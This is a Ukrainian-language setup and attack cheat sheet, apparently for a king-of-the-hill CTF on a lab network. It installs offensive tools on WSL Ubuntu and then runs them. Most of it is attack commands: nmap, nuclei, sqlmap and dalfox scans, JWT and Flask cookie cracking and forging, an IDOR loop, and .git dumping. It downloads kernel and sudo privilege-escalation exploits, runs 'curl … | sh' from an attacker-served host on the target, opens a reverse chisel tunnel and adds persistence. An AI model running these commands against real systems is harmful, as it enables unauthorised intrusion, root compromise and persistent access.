# Setup та запуск тулз на WSL Ubuntu (не Kali)

> Реальні команди під **WSL Ubuntu** (перевірено 13.11.2026 на `resolute`/25.10).
> Відрізняється від Kali: `seclists`/`exploitdb` **не** в apt, `dirb` словники в іншому
> шляху, `nuclei`/`dalfox` ставляться через `go`. Усе — **підготовка наперед**.
>
> ⚠ Під час етапів (14.11) AI заборонений (правило 3.6). Вимкни фонові Codex/Copilot/Cursor.

---

## 1. Встановлення (один раз, напередодні)

### 1.1 Веб-арсенал (головний напрям)
```bash
# базове з apt (seclists і exploitdb СВІДОМО прибрані — їх в Ubuntu apt немає)
sudo apt update
sudo apt install -y nmap ffuf gobuster sqlmap hashcat john \
  whatweb nikto dirb curl wget git make gcc pipx golang-go ruby ruby-dev

# wordlist rockyou (прямим завантаженням — 133 МБ)
sudo mkdir -p /usr/share/wordlists
sudo wget -O /usr/share/wordlists/rockyou.txt \
  https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt

# dirb словники в Ubuntu лежать не там, де чекає гайд — зроби симлінк:
sudo mkdir -p /usr/share/wordlists/dirb
sudo ln -sf /usr/share/dirb/wordlists/* /usr/share/wordlists/dirb/

# nuclei + dalfox (через go; PATH додається в ~/.bashrc)
go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest
go install github.com/hahwul/dalfox/v2@latest
echo 'export PATH=$PATH:$(go env GOPATH)/bin' >> ~/.bashrc
export PATH=$PATH:$(go env GOPATH)/bin
nuclei -update-templates          # ОБОВ'ЯЗКОВО до етапу — на цілі інтернету нема

# JWT / git-dumper
pipx install flask-unsign
pipx install git-dumper
pipx ensurepath
git clone --depth 1 https://github.com/ticarpi/jwt_tool ~/ctf/tools/jwt_tool
pip3 install --break-system-packages pycryptodomex termcolor cryptography requests

# wpscan — лише якщо чекаєш WordPress
sudo gem install wpscan
```

### 1.2 Privesc-арсенал у `~/ctf/tools` (для етапу ПІСЛЯ фfutхолда)
```bash
sudo apt install -y busybox-static musl-tools socat netcat-traditional

wget -O ~/ctf/tools/linpeas.sh https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh
wget -O ~/ctf/tools/pspy64 https://github.com/DominicBreuker/pspy/releases/download/v1.2.0/pspy64
wget -O ~/ctf/tools/lse.sh https://raw.githubusercontent.com/diego-treitos/linux-smart-enumeration/master/lse.sh
cp "$(command -v busybox)" ~/ctf/tools/busybox

# chisel (увага: зберігати як .gz, потім розпакувати)
wget -O ~/ctf/tools/chisel.gz https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_linux_amd64.gz
gunzip ~/ctf/tools/chisel.gz

# CVE-PoC
git clone --depth 1 https://github.com/ly4k/PwnKit ~/ctf/tools/pwnkit
git clone --depth 1 https://github.com/blasty/CVE-2021-3156 ~/ctf/tools/samedit && make -C ~/ctf/tools/samedit
git clone --depth 1 https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits ~/ctf/tools/dirtypipe && bash ~/ctf/tools/dirtypipe/compile.sh
git clone --depth 1 https://github.com/pr0v3rbs/CVE-2025-32463_chwoot ~/ctf/tools/chwoot
wget -O ~/ctf/tools/cve-2024-1086 https://github.com/Notselwyn/CVE-2024-1086/releases/download/v1.0.0/exploit

chmod +x ~/ctf/tools/{linpeas.sh,pspy64,lse.sh,busybox,chisel,cve-2024-1086}
```

### 1.3 Перевірка, що все стало
```bash
for t in nmap whatweb nikto nuclei ffuf gobuster sqlmap dalfox hashcat flask-unsign git-dumper; do
  printf '%-13s %s\n' "$t" "$(command -v "$t" || echo MISS)"; done
ls -la /usr/share/wordlists/rockyou.txt /usr/share/wordlists/dirb/common.txt
file ~/ctf/tools/{busybox,chisel,pspy64,cve-2024-1086} ~/ctf/tools/pwnkit/PwnKit ~/ctf/tools/samedit/sudo-hax-me-a-sandwich
```

---

## 2. Запуск — ВЕБ (головний напрям)

Підстав свій `<G>` (номер групи) замість `N`. Ціль — завжди `10.0.<G>0.10`.

| Етап | Команда |
|---|---|
| порт-скан | `nmap -Pn -sV -sC -p- --min-rate 1000 10.0.N0.10 -oN fast.txt` |
| фінгерпринт | `whatweb -a3 http://10.0.N0.10/` · `curl -sI http://10.0.N0.10/` |
| CVE-скан | `nuclei -u http://10.0.N0.10/ -severity critical,high -tags cve,exposure,misconfig,default-login -exclude-tags dos -rate-limit 60` |
| веб-скан | `nikto -host http://10.0.N0.10/ -maxtime 120` |
| дир-фаззинг | `ffuf -s -w /usr/share/wordlists/dirb/common.txt -u http://10.0.N0.10/FUZZ -mc 200,204,301,302,401,403 -rate 40` |
| або | `gobuster dir -u http://10.0.N0.10/ -w /usr/share/wordlists/dirb/common.txt` |
| SQLi | `sqlmap -u "http://10.0.N0.10/item?id=1" --batch --dbs --threads 1` |
| XSS | `dalfox url http://10.0.N0.10/?q=test --skip-bav` |
| злити .git | `git-dumper http://10.0.N0.10/.git/ ./repo && cd repo && git log -p \| grep -iE 'pass\|key\|flag'` |
| WordPress | `wpscan --url http://10.0.N0.10/ --enumerate u,vp` |

### JWT (Broken Access Control)
```bash
echo "<JWT>" | cut -d. -f2 | tr '_-' '/+' | base64 -d          # декод payload
python3 ~/ctf/tools/jwt_tool/jwt_tool.py "<JWT>" -C -d /usr/share/wordlists/rockyou.txt  # брут секрету
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt      # альтернатива брутфорсу
flask-unsign --unsign --cookie "<cookie>" --wordlist /usr/share/wordlists/rockyou.txt    # Flask session
flask-unsign --sign --cookie "{'user':'admin'}" --secret '<знайдений>'
```

### IDOR
```bash
for i in $(seq 1 50); do echo -n "$i: "; curl -s -b "session=<наша>" http://10.0.N0.10/api/user/$i | head -c 80; echo; done
```

---

## 3. Запуск — PRIVESC (ПІСЛЯ того, як маєш shell на цілі)

**Крок 1.** Роздати тулзи з `~/ctf/tools` — на СВОЄМУ WSL:
```bash
cd ~/ctf/tools && python3 -m http.server 80        # глушити ОДРАЗУ після стягування!
```
**Крок 2.** Стягнути й запустити на ЦІЛІ (`10.8.<G>.x` — твій VPN-IP):
```bash
# enum
curl http://10.8.G.x/linpeas.sh | sh
curl http://10.8.G.x/pspy64 -o /tmp/p && chmod +x /tmp/p && /tmp/p
curl http://10.8.G.x/lse.sh | bash -s -- -l1
# якщо на цілі нема curl/wget:
curl http://10.8.G.x/busybox -o /tmp/bb && chmod +x /tmp/bb && /tmp/bb wget http://10.8.G.x/linpeas.sh
```
**Крок 3.** Запуск експлойта під знайдений вектор (стягуєш так само через http.server):
```bash
/tmp/PwnKit                                   # CVE-2021-4034 — перший вибір
/tmp/sudo-hax-me-a-sandwich                   # CVE-2021-3156 Baron Samedit
/tmp/exploit-1                                # CVE-2022-0847 DirtyPipe (пише /etc/passwd, відновлює)
bash /tmp/sudo-chwoot.sh                      # CVE-2025-32463 (sudo 1.9.14–1.9.17)
/tmp/cve-2024-1086                            # nf_tables — КРАЙНІЙ ВИПАДОК (валить ядро)
```
**Крок 4.** Root → утримання → патч:
```bash
bash deploy.sh                                # king.txt + persistence ПЕРШИМ
# далі PATCH.md (закрити свою діру) і kothmon.sh (моніторинг)
```

### chisel — тунель до внутрішніх портів (за потреби)
```bash
# [WSL]  ./chisel server -p 9000 --reverse
# [ЦІЛЬ] ./chisel client 10.8.G.x:9000 R:8080:127.0.0.1:8080
```

---

## 4. Шляхи, які на Ubuntu інші, ніж у гайді (щоб не губитись)

| Що | Kali (гайд) | Ubuntu (у тебе) |
|---|---|---|
| dirb словники | `/usr/share/wordlists/dirb/` | `/usr/share/dirb/wordlists/` (симлінк у §1.1 вирівнює) |
| rockyou | `/usr/share/wordlists/rockyou.txt.gz` | завантажено прямо в `/usr/share/wordlists/rockyou.txt` |
| go-бінарники (nuclei/dalfox) | у PATH | `~/go/bin` (додано в `~/.bashrc`) |
| pipx-тулзи (flask-unsign) | у PATH | `~/.local/bin` (`pipx ensurepath`) |
| seclists | `apt install seclists` | немає в apt → `git clone` за потреби |
| exploitdb/searchsploit | `apt install exploitdb` | немає в apt → `git clone gitlab.../exploitdb` |
